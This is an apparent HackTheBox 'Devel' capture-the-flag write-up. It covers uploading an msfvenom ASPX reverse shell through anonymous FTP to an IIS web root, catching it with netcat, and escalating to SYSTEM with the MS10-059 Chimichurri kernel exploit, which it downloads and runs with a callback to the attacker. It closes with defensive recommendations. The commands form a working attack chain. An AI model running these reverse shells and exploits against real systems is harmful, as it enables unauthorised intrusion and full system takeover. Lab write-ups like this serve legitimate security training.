# HackTheBox: Devel Writeup
A professional walkthrough detailing the exploitation of a Windows IIS web server via misconfigured FTP services, followed by local privilege escalation to system level using a kernel-mode exploit.

---

## Technical Overview
* **Target OS:** Windows (Legacy Architecture)
* **IP Address:** `10.10.10.5`
* **Difficulty:** Easy
* **Core Vulnerabilities:** Anonymous FTP Write Permissions & MS10-059 (Chimichurri / Local Privilege Escalation)
* **Objective:** Gain initial footholds via ASPX web shells and elevate privileges to NT AUTHORITY\SYSTEM.

---

## 1. Enumeration & Reconnaissance

The engagement begins with a rapid full-port TCP SYN scan, disabling host discovery (`-Pn`) and DNS resolution (`-n`) to map out all accessible entry points efficiently.

```bash
nmap -Pn -n -sS -p- --min-rate 5000 10.10.10.5

```

### Targeted Service & Vulnerability Auditing

The initial sweep reveals two highly critical ports open. We run a secondary targeted scan to perform aggressive service versioning (`-sCV`) and script-based vulnerability auditing:

```bash
nmap -sCV -p21,80 --script="safe and vuln" --min-rate 5000 10.10.10.5

```

### Scan Results

* **Port 21:** FTP (Microsoft ftpd) — *Crucially, anonymous login is allowed.*
* **Port 80:** HTTP (Microsoft IIS 7.5)

---

## 2. Initial Foothold & Weaponization

### Exploiting Anonymous FTP

We connect to the FTP service using standard anonymous credentials (`anonymous` / no password) to audit the directory contents and test permissions.

```bash
ftp 10.10.10.5 21
# User: anonymous
# Password: [ENTER]

```

Cross-referencing the file structure indicates that the FTP root directory is directly mapped to the web root directory (`/inetpub/wwwroot`) of the IIS server. This misconfiguration allows us to upload files and execute them over HTTP.

### Payload Generation

Since the target runs Microsoft IIS 7.5, we generate a non-staged standalone `.aspx` reverse shell payload using `msfvenom`:

```bash
msfvenom -p windows/reverse_shell_tcp LHOST=<YOUR_TUN0_IP> LPORT=<PORT_1> -f aspx -o shell.aspx

```

### Staging the Shell

We return to our active FTP session, switch to **binary mode** to ensure file integrity during transit, and upload the web shell:

```ftp
ftp> binary
ftp> put shell.aspx

```

### Catching the Connection

Set up a local Netcat listener to capture the incoming connection:

```bash
nc -lvnp <PORT_1>

```

Trigger execution by requesting the uploaded ASPX file via a web browser or `curl`:

```bash
curl [http://10.10.10.5/shell.aspx](http://10.10.10.5/shell.aspx)

```

---

## 3. Local Reconnaissance & Privilege Assessment

Once the reverse shell connects, we audit our current session context:

```cmd
c:\windows\system32\inetsrv> whoami
iis apppool\web

```

We are running in a low-privileged service account context. Next, we check the assigned privileges of the process token:

```cmd
c:\windows\system32\inetsrv> whoami /priv

```

* **Finding:** The **`SeImpersonatePrivilege`** is explicitly enabled. This privilege allows a service to impersonate a client after authentication, making the machine highly vulnerable to Token Impersonation attacks (such as RottenPotato) or specific older Kernel exploits that leverage service account escalation.

---

## 4. Local Privilege Escalation (LPE)

System enumeration reveals that the underlying OS kernel is susceptible to **MS10-059 (Chimichurri)**, an exploit that allows local privilege escalation via a vulnerability in the Windows tracking subsystem.

### Transferring the Exploit

We download the pre-compiled exploit binary from a trusted repository and leverage our existing FTP upload vector to transfer the executable directly into the web root:

```bash
# On attack machine
wget [https://github.com/egre55/windows-kernel-exploits/raw/master/MS10-059%3A%20Chimichurri/Compiled/Chimichurri.exe](https://github.com/egre55/windows-kernel-exploits/raw/master/MS10-059%3A%20Chimichurri/Compiled/Chimichurri.exe)

# Upload via FTP
ftp> binary
ftp> put Chimichurri.exe

```

### Executing the Kernel Exploit

Within our active Windows shell, we navigate to the web root directory where the binary was staged:

```cmd
cd C:\inetpub\wwwroot

```

We spin up a second Netcat listener on our attack machine to catch the elevated administrative shell:

```bash
nc -lvnp <PORT_2>

```

Now, we fire the exploit binary, passing our attack IP and the new listener port as arguments:

```cmd
Chimichurri.exe <YOUR_TUN0_IP> <PORT_2>

```

---

## 5. Post-Exploitation & Looting

The exploit runs successfully, triggering a callback from the kernel-level process and granting us maximum operating system control:

```cmd
C:\WINDOWS\system32> whoami
nt authority\system

```

### Flag Retrieval

With full administrative access, we safely extract both the user and root flags from their respective user directories:

```cmd
:: Access User Flag
type C:\Users\babis\Desktop\user.txt

:: Access Root Flag
type C:\Users\Administrator\Desktop\root.txt

```

---

## Key Takeaways & Defensive Recommendations

1. **Disable Anonymous FTP Writes:** Anonymous access should never be granted write permissions. If anonymous read access is required for public files, ensure the directory is completely isolated from the web server's execution paths (`/inetpub/wwwroot`).
2. **Enforce Least Privilege on IIS Pools:** Ensure application pools run under restricted identity structures and review if highly volatile privileges like `SeImpersonatePrivilege` are strictly necessary.
3. **Patch Management:** This compromise was made possible by an unpatched Windows Kernel (MS10-059). Routine enterprise patch cycles must be enforced to neutralize known local privilege escalation vectors.
